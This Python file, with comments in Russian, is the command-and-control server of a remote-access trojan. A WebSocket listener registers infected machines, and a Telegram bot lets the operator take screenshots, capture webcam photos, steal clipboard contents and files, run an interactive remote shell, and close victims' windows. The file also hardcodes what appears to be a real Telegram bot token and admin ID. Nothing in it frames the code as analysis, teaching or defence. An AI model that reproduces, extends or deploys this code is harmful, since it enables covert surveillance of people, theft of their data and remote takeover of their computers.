import asyncio
import base64
import json
import logging
import secrets
import subprocess
import sys
from datetime import datetime
from pathlib import Path
from typing import Any, Dict, Optional

from aiogram import Bot, Dispatcher, F, Router
from aiogram.client.session.aiohttp import AiohttpSession
from aiogram.filters import Command
from aiogram.fsm.context import FSMContext
from aiogram.fsm.state import State, StatesGroup
from aiogram.types import (
    BufferedInputFile,
    CallbackQuery,
    FSInputFile,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    KeyboardButton,
    Message,
    ReplyKeyboardMarkup,
    ReplyKeyboardRemove,
)
import websockets
from websockets.asyncio.server import ServerConnection


HOST = "0.0.0.0"
PORT = 8765
SAVE_DIR = Path(".")

# Настройки Telegram (замените на свои)
TELEGRAM_TOKEN = "8652985183:AAHMEpMEEa8A2ppdf3Kl5TDQaMNnDQ-hbyw"
ADMIN_CHAT_ID = 5183449275  # Ваш ID

# Глобальные объекты
bot: Optional[Bot] = None
dp = Dispatcher()
router = Router()

# Хранилище подключенных клиентов: {client_id: {"ws": ServerConnection, "info": dict}}
connected_clients: Dict[str, Dict[str, Any]] = {}

# Токены для кнопок воспроизведения аудио (callback_data ограничен 64 байтами)
play_file_tokens: Dict[str, tuple[str, str]] = {}

# Для отправки файлов из WebSocket-обработчика (где нет объекта Message)
last_admin_id: int = ADMIN_CHAT_ID

class ShellState(StatesGroup):
    is_active = State()
    target_client = State()

# --- Вспомогательные функции ---

def list_clients():
    if not connected_clients:
        print("[i] No clients connected.")
        return
    print(f"[i] Connected clients ({len(connected_clients)}):")
    for cid, data in connected_clients.items():
        addr = data["ws"].remote_address
        print(f"  - {cid} @ {addr}")


async def send_ws(cid: str, payload: dict) -> bool:
    """Отправляет JSON-команду клиенту. Возвращает False если клиент не найден."""
    entry = connected_clients.get(cid)
    if not entry:
        return False
    await entry["ws"].send(json.dumps(payload))
    return True


def build_volume_levels_keyboard(cid: str) -> InlineKeyboardMarkup:
    levels = (0, 25, 50, 75, 100)
    row = [
        InlineKeyboardButton(text=f"{p}%", callback_data=f"vol_set_{cid}_{p}")
        for p in levels
    ]
    return InlineKeyboardMarkup(inline_keyboard=[row])


def truncate_label(text: str, max_len: int = 40) -> str:
    return text if len(text) <= max_len else f"{text[:max_len - 1]}…"


def make_play_file_keyboard(cid: str, files: list[str]) -> InlineKeyboardMarkup:
    rows: list[list[InlineKeyboardButton]] = []
    for filename in files:
        token = secrets.token_urlsafe(8)
        while token in play_file_tokens:
            token = secrets.token_urlsafe(8)
        play_file_tokens[token] = (cid, filename)
        rows.append([InlineKeyboardButton(
            text=truncate_label(filename),
            callback_data=f"play_file:{token}",
        )])
    return InlineKeyboardMarkup(inline_keyboard=rows)

# --- Обработчики Telegram ---

@router.message(Command("start"))
async def cmd_start(message: Message):
    global last_admin_id
    last_admin_id = message.from_user.id
    if message.from_user.id != ADMIN_CHAT_ID:
        return
    
    kb = ReplyKeyboardMarkup(
        keyboard=[[KeyboardButton(text="Список клиентов")]],
        resize_keyboard=True
    )
    await message.answer("Управление сервером запущено.", reply_markup=kb)

@router.message(F.text == "Список клиентов")
async def tg_list_clients(message: Message):
    if message.from_user.id != ADMIN_CHAT_ID:
        return

    if not connected_clients:
        await message.answer("Нет активных подключений.")
        return

    for cid, data in connected_clients.items():
        info = data.get("info", {})
        text = (
            f"🆔 ID: `{cid}`\n"
            f"💻 ОС: {info.get('os', 'Unknown')}\n"
            f"👤 Host: {info.get('hostname', 'Unknown')}\n"
            f"🧠 RAM: {info.get('ram_total', 'Unknown')}"
        )
        
        kb = InlineKeyboardMarkup(inline_keyboard=[
            [InlineKeyboardButton(text="📸 Скриншот", callback_data=f"scr_{cid}"),
             InlineKeyboardButton(text="📷 Камера", callback_data=f"cam_{cid}")],
            [InlineKeyboardButton(text="🐚 Shell", callback_data=f"sh_{cid}"),
             InlineKeyboardButton(text="🔊 Звук", callback_data=f"vol_{cid}")],
            [InlineKeyboardButton(text="🎵 Аудио файлы", callback_data=f"audio_{cid}")],
            [InlineKeyboardButton(text="🗕 Свернуть всё", callback_data=f"min_{cid}"),
             InlineKeyboardButton(text="❌ Закрыть всё", callback_data=f"close_{cid}")],
        ])
        await message.answer(text, reply_markup=kb, parse_mode="Markdown")

@router.callback_query(F.data.startswith("scr_"))
async def cb_screenshot(callback: CallbackQuery):
    cid = callback.data[4:]
    if await send_ws(cid, {"action": "screenshot"}):
        await callback.answer("Запрос скриншота отправлен.")
    else:
        await callback.answer("Клиент отключен.")

@router.callback_query(F.data.startswith("cam_"))
async def cb_webcam(callback: CallbackQuery):
    cid = callback.data[4:]
    if await send_ws(cid, {"action": "webcam"}):
        await callback.answer("Запрос фото с камеры отправлен.")
    else:
        await callback.answer("Клиент отключен.")


# --- Громкость ---

@router.callback_query(F.data.startswith("vol_") & ~F.data.startswith("vol_set_"))
async def cb_volume_menu(callback: CallbackQuery):
    cid = callback.data[4:]
    if cid not in connected_clients:
        await callback.answer("Клиент отключен.")
        return
    await callback.message.answer(
        f"🔊 Выберите уровень громкости для `{cid}`:",
        reply_markup=build_volume_levels_keyboard(cid),
        parse_mode="Markdown",
    )
    await callback.answer()


@router.callback_query(F.data.startswith("vol_set_"))
async def cb_volume_set(callback: CallbackQuery):
    # формат: vol_set_<cid>_<level>
    parts = callback.data[8:].rsplit("_", 1)
    if len(parts) != 2:
        await callback.answer("Ошибка данных.", show_alert=True)
        return
    cid, level_str = parts
    try:
        level = int(level_str)
    except ValueError:
        await callback.answer("Некорректный уровень.", show_alert=True)
        return
    if await send_ws(cid, {"action": "set_volume", "level": level}):
        await callback.answer(f"Громкость {level}% отправлена.")
        await callback.message.answer(f"🔊 Установлена громкость {level}% для `{cid}`", parse_mode="Markdown")
    else:
        await callback.answer("Клиент отключен.")


# --- Аудио файлы ---

@router.callback_query(F.data.startswith("audio_"))
async def cb_audio_files(callback: CallbackQuery):
    cid = callback.data[6:]
    if await send_ws(cid, {"action": "list_audio"}):
        await callback.answer("Запрос списка аудио отправлен.")
        await callback.message.answer(f"🎵 Запрошен список аудио от `{cid}`...", parse_mode="Markdown")
    else:
        await callback.answer("Клиент отключен.")


@router.callback_query(F.data.startswith("play_file:"))
async def cb_play_file(callback: CallbackQuery):
    token = callback.data[len("play_file:"):]
    resolved = play_file_tokens.get(token)
    if not resolved:
        await callback.answer("Кнопка устарела.", show_alert=True)
        return
    cid, filename = resolved
    if await send_ws(cid, {"action": "play_audio", "file_path": filename}):
        await callback.answer("Воспроизведение запущено.")
        await callback.message.answer(f"▶️ Воспроизводится на `{cid}`: {filename}", parse_mode="Markdown")
    else:
        await callback.answer("Клиент отключен.")


# --- Свернуть / Закрыть окна ---

@router.callback_query(F.data.startswith("min_"))
async def cb_minimize(callback: CallbackQuery):
    cid = callback.data[4:]
    if await send_ws(cid, {"action": "minimize_all"}):
        await callback.answer("Команда свернуть отправлена.")
    else:
        await callback.answer("Клиент отключен.")


@router.callback_query(F.data.startswith("close_"))
async def cb_close_all(callback: CallbackQuery):
    cid = callback.data[6:]
    if await send_ws(cid, {"action": "close_all"}):
        await callback.answer("Команда закрыть все отправлена.")
        await callback.message.answer(f"❌ Закрытие всех окон на `{cid}`", parse_mode="Markdown")
    else:
        await callback.answer("Клиент отключен.")

@router.callback_query(F.data.startswith("sh_"))
async def cb_shell_start(callback: CallbackQuery, state: FSMContext):
    cid = callback.data.split("_")[1]
    global last_admin_id
    last_admin_id = callback.from_user.id

    await state.set_state(ShellState.is_active)
    await state.update_data(target_client=cid)
    
    kb = ReplyKeyboardMarkup(keyboard=[[KeyboardButton(text="Выйти из Shell")]], resize_keyboard=True)
    await bot.send_message(callback.from_user.id, f"🐚 Режим Shell активен для `{cid}`\nДля скачивания используйте: `copy <путь>`", reply_markup=kb, parse_mode="Markdown")
    await callback.answer()

@router.message(ShellState.is_active, F.text == "Выйти из Shell")
async def cmd_shell_exit(message: Message, state: FSMContext):
    await state.clear()
    kb = ReplyKeyboardMarkup(keyboard=[[KeyboardButton(text="Список клиентов")]], resize_keyboard=True)
    await message.answer("Режим Shell завершен.", reply_markup=kb)

@router.message(ShellState.is_active)
async def shell_command_handler(message: Message, state: FSMContext):
    global last_admin_id
    last_admin_id = message.from_user.id
    
    data = await state.get_data()
    cid = data.get("target_client")
    
    if cid in connected_clients:
        await connected_clients[cid]["ws"].send(json.dumps({
            "action": "shell",
            "command": message.text
        }))
    else:
        await message.answer("Ошибка: клиент отключился.")
        await state.clear()

# --- WebSocket сервер ---

async def handle_client(ws: ServerConnection):
    client_id = "Unknown"
    try:
        async for message in ws:
            data = json.loads(message)
            msg_type = data.get("type")

            if msg_type == "sys_info":
                client_id = data.get("client_id", f"node-{secrets.token_hex(4)}")

                # Если клиент с таким ID уже подключён — выбиваем старое соединение
                existing = connected_clients.get(client_id)
                if existing and existing["ws"] is not ws:
                    print(f"[~] Evicting stale session for {client_id}")
                    try:
                        await existing["ws"].close()
                    except Exception:
                        pass

                connected_clients[client_id] = {"ws": ws, "info": data}
                print(f"[+] Client connected: {client_id}")

            elif msg_type == "info":
                info_msg = data.get("message", "")
                print(f"[i] Info from {client_id}: {info_msg}")
                if bot and info_msg:
                    await bot.send_message(last_admin_id, f"ℹ️ `{client_id}`: {info_msg}", parse_mode="Markdown")

            elif msg_type == "audio_list":
                files = data.get("files", [])
                print(f"[+] Audio list from {client_id}: {len(files)} files")
                if bot:
                    if files:
                        await bot.send_message(
                            last_admin_id,
                            f"🎵 Аудио файлы на `{client_id}` (нажмите для воспроизведения):",
                            reply_markup=make_play_file_keyboard(client_id, files),
                            parse_mode="Markdown",
                        )
                    else:
                        await bot.send_message(last_admin_id, f"🎵 Аудио файлы на `{client_id}`: не найдено.", parse_mode="Markdown")

            elif msg_type == "screenshot_result":
                image_data = base64.b64decode(data.get("data"))
                photo = BufferedInputFile(image_data, filename="screenshot.png")
                await bot.send_photo(ADMIN_CHAT_ID, photo, caption=f"📸 Скриншот: {client_id}")

            elif msg_type == "webcam_result":
                image_data = base64.b64decode(data.get("data"))
                photo = BufferedInputFile(image_data, filename="webcam.png")
                await bot.send_photo(ADMIN_CHAT_ID, photo, caption=f"📷 Камера: {client_id}")

            elif msg_type == "shell_result":
                output = data.get("output", "(empty)")
                print(f"[+] Shell result from {client_id}: {output[:80]!r}{'...' if len(output) > 80 else ''}")
                if bot:
                    MAX_OUTPUT = 3800
                    display = output[:MAX_OUTPUT]
                    truncated = len(output) > MAX_OUTPUT
                    display = display.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                    text = f"<b>🐚 {client_id}:</b>\n<code>{display}</code>"
                    if truncated:
                        text += "\n<b>[TRUNCATED]</b>"
                    await bot.send_message(last_admin_id, text, parse_mode="HTML")

            elif msg_type == "file_result":
                filename = data.get("filename", "downloaded_file")
                file_bytes = base64.b64decode(data.get("data"))
                doc = BufferedInputFile(file_bytes, filename=filename)
                await bot.send_document(last_admin_id, doc, caption=f"📁 Файл от `{client_id}`")

            elif msg_type == "clipboard_data":
                text = data.get("text", "")
                print(f"[+] Clipboard from {client_id}: {text[:80]!r}{'...' if len(text) > 80 else ''}")
                if bot and text:
                    MAX_CLIP = 3800
                    display = text[:MAX_CLIP]
                    truncated = len(text) > MAX_CLIP
                    display = display.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
                    msg = f"📋 <b>Буфер обмена</b> [{client_id}]:\n<code>{display}</code>"
                    if truncated:
                        msg += "\n<b>[TRUNCATED]</b>"
                    await bot.send_message(last_admin_id, msg, parse_mode="HTML")

    except Exception as e:
        print(f"[!] Error handling client {client_id}: {e}")
    finally:
        if client_id in connected_clients:
            del connected_clients[client_id]
            print(f"[-] Client disconnected: {client_id}")

async def run_ws_server():
    async with websockets.serve(handle_client, HOST, PORT, max_size=50 * 1024 * 1024):
        print(f"[*] WebSocket server started on {HOST}:{PORT}")
        await asyncio.get_running_loop().create_future()

async def run_telegram_bot():
    dp.include_router(router)
    print("[*] Telegram bot starting...")
    await dp.start_polling(bot)

async def terminal_input_handler():
    loop = asyncio.get_event_loop()
    print("[i] Terminal commands: list, exit, quit")

    while True:
        line = await loop.run_in_executor(None, sys.stdin.readline)
        if not line:
            await asyncio.sleep(0.1)
            continue

        cmd = line.strip().lower()
        if not cmd:
            continue

        if cmd in {"exit", "quit"}:
            print("[i] Shutdown requested from terminal...")
            current = asyncio.current_task()
            for task in asyncio.all_tasks():
                if task is not current:
                    task.cancel()
            return

        if cmd == "list":
            list_clients()
            continue

async def main() -> None:
    global bot
    logging.getLogger("websockets.server").setLevel(logging.CRITICAL)
    # Прямое подключение без прокси
    session = AiohttpSession()
    bot = Bot(token=TELEGRAM_TOKEN, session=session)
    
    try:
        await asyncio.gather(
            run_ws_server(),
            run_telegram_bot(),
            terminal_input_handler(),
        )
    except asyncio.CancelledError:
        pass

if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        pass